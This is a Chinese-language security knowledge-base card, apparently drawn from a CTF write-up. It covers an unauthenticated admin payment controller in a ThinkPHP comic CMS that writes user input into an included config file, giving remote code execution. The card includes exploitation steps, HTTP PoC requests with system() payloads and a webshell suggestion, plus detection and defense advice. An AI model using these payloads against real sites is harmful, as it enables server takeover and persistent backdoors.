---
id: web-php-rce-xiaohuanxiong-payment-controller-config-file-write
title: 漫画 CMS 后台支付控制器未鉴权：index 把 json 参数原文 file_put_contents 进 config/payment.php，配置加载 include 触发任意 PHP 代码执行
type: scenario
domain: web
path: web/php/rce
technique: unauth-admin-controller-config-file-write-php-include-rce
tags:
- web
- php
- thinkphp
- cms
- auth
- file-write
- rce
- config
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1131
  verified_at: '2026-12-13T07:53:12+08:00'
  notes: 已对照原文全文与23张图片核对：原文Payment.php index未鉴权、input(json)原文file_put_contents到config/payment.php，img05源码、img06支付设置页(版本2.0.0)、img07/08写phpinfo并回显、img09/10 system(ls /)回显、img11配置代码写cat /flag、img12 flag回显均吻合；卡片隐去目标IP与flag值；原参考的同场景既有卡已被回收，本卡为唯一留存覆盖；标题/别名/正文无比赛名
url: /docs/web/php/rce/web-php-rce-xiaohuanxiong-payment-controller-config-file-write/
draft: false
kb_aliases:
- 小浣熊漫画 CMS 未授权
- Payment 控制器未鉴权
- 支付配置写入 payment.php
- file_put_contents 配置文件 getshell
- ThinkPHP 配置目录写马
- 后台控制器缺鉴权
---

## 一句话结论

ThinkPHP 漫画 CMS 的后台支付控制器 `Payment` 继承 BaseAdmin 却未在路由/中间件上落实登录校验，任意人可访问 `/admin/payment` 及其 action；其 `index()` 在 POST 时把请求参数 `json` 的原文直接 `file_put_contents` 到应用根目录的 `config/payment.php`，而该配置文件会在后续请求的配置加载阶段被 PHP include，写入的 `<?php ... ?>` 便以应用进程身份执行，形成未授权任意 PHP 代码执行（写 phpinfo/`system("cat /flag")` 均可直接回显）。

## 原理

- **未鉴权入口**：控制器 `app\admin\controller\Payment extends BaseAdmin`，`initialize()` 只调用父类初始化并注入 `FinanceService`，没有校验会话/权限；路由 `/admin/payment` 及其方法可被未登录请求直接命中，`index()` 的 POST 分支立即进入写文件逻辑。
- **任意内容写入**：`$content = input('json'); file_put_contents(App::getRootPath() . 'config/payment.php', $content);`——`json` 参数不被解析/校验/过滤，原样作为整个文件内容写入；写入路径固定但不在 `public`，也不需要路径穿越。
- **执行点**：`config/payment.php` 属于应用配置目录，框架在每次请求启动时加载（glob `config/*.php`/include 配置），写入的 `<?php phpinfo();?>` 或 `<?php system("ls /");?>` 在随后的任意请求中被 include 执行；`index()` 自己随后也会 `file_get_contents` 该文件并渲染，因此访问 `/admin/payment` 即可看到代码执行回显。
- **为什么能覆盖**：文件已存在不影响 `file_put_contents` 覆写；内容不以合法配置数组为目标，PHP 解析器只要求 `<?php` 之后是合法语句，形如 `<?php system("cat /flag");?>` 的"配置"同样会被执行。
- **本质**：两个缺陷叠加——(1) 管理端控制器/路由缺失鉴权（只继承基类不做校验）；(2) 用户可控内容写入"会被 include 的代码文件"（把数据目录当配置文件的信任边界错位）。
- **影响**：未授权 RCE；写入内容既是 webshell 也可作为持久化后门，直到配置被人工修复。

## 触发条件

- 目标为存在该支付控制器与 `config/payment.php` 配置加载逻辑的 CMS/应用（原文版本 2.0.0 界面，影响范围以实际代码为准）。
- `/admin/payment`（及同类 admin 控制器路由）未挂载登录/权限中间件，匿名可 POST。
- 应用以 PHP include/require 方式加载 `config/*.php`（ThinkPHP 配置目录默认如此），且 web 进程对 config 目录有写权限。
- `json` 参数无长度/内容/扩展名校验。

## 利用步骤

1. **确认未鉴权**：直接访问 `GET /admin/payment`，未登录也能进入"支付配置"页面（页面即后台功能）。
2. **写入探测代码**：`POST /admin/payment`，body `json=<?php phpinfo();?>`，提交后再次访问 `/admin/payment`，页面出现 PHP 版本信息，证明写入的配置被 include 执行。
3. **执行系统命令**：`POST /admin/payment`，body `json=<?php system("ls /");?>`，访问 `/admin/payment` 或任意页面查看命令输出。
4. **读取目标/持久化**：写入 `<?php system("cat /flag");?>` 或一句话 webshell（注意配置加载可能对每次请求都执行，输出会出现在响应最前部）。

## PoC

```http
### 1) 未登录直接写 phpinfo 到配置
POST /admin/payment HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Content-Length: 23

json=<?php phpinfo();?>

### 2) 访问触发配置加载执行
GET /admin/payment HTTP/1.1
Host: <target>

### 3) 写命令执行
POST /admin/payment HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

json=<?php system("ls /");?>

### 4) 读 flag
POST /admin/payment HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

json=<?php system("cat /flag");?>
```

说明：原文截图显示 phpinfo 与 `ls /` 输出在页面中直接回显，最终读取到 flag；本卡已隐去目标地址与 flag 值，未复跑。

## 变体与关联

- **同类"配置写入 → include 执行"**：`[[web-php-framework-74cms-tpl-dir-config-php-injection]]`（后台参数拼进 config.php 闭合数组字符串）、`[[web-php-framework-thinkphp32-config-cache-admin-setting-webshell]]`（配置缓存文件注释逃逸）、`[[web-php-rce-nzcms-wxpay-config-const-injection-webshell]]`（支付配置常量注入）。本卡为整文件原文写入，不需要构造语法闭合。
- **同类"未授权后台控制器 + 任意文件写"**：`[[web-php-rce-zbzcms-run-ajax-wenjian-edit-file-write]]`（未授权 action 直接 file_put_contents 到 web 目录）、`[[web-php-rce-lmxcms-template-edit-dir-traversal-file-write]]`。
- **变体**：写入目标可换成 `config/*.php`、`route/*.php`、模板缓存、`runtime` 缓存、`.env` 等被 include/解析的路径；若 config 目录不可写，可尝试写日志/缓存后包含，或结合上传覆盖。
- **边界**：config 目录只读、配置加载先做语法/结构校验、admin 路由统一挂鉴权、PHP 以只读方式部署时，本链失效。

## 检测与防御

- **鉴权**：所有 admin 控制器在框架层强制登录与权限校验（中间件/基类统一拦截），不依赖控制器继承；对后台路由做匿名访问回归测试。
- **写文件安全**：禁止把请求参数原文写入代码文件；支付配置改存数据库/JSON（非 `.php`），路径固定且不在 include 范围；确需生成 PHP 配置时用 `var_export` 序列化数组并校验键白名单，禁止出现 `<?php` 以外的可执行片段。
- **权限**：Web 进程对 `config/`、`route/` 等代码目录只读，写目录与执行目录分离。
- **检测信号**：匿名 POST `/admin/payment`；`config/payment.php` 内容突变且含 `<?php`；页面响应头部出现 phpinfo/命令输出；配置目录文件的 mtime 与后台操作日志不对应。
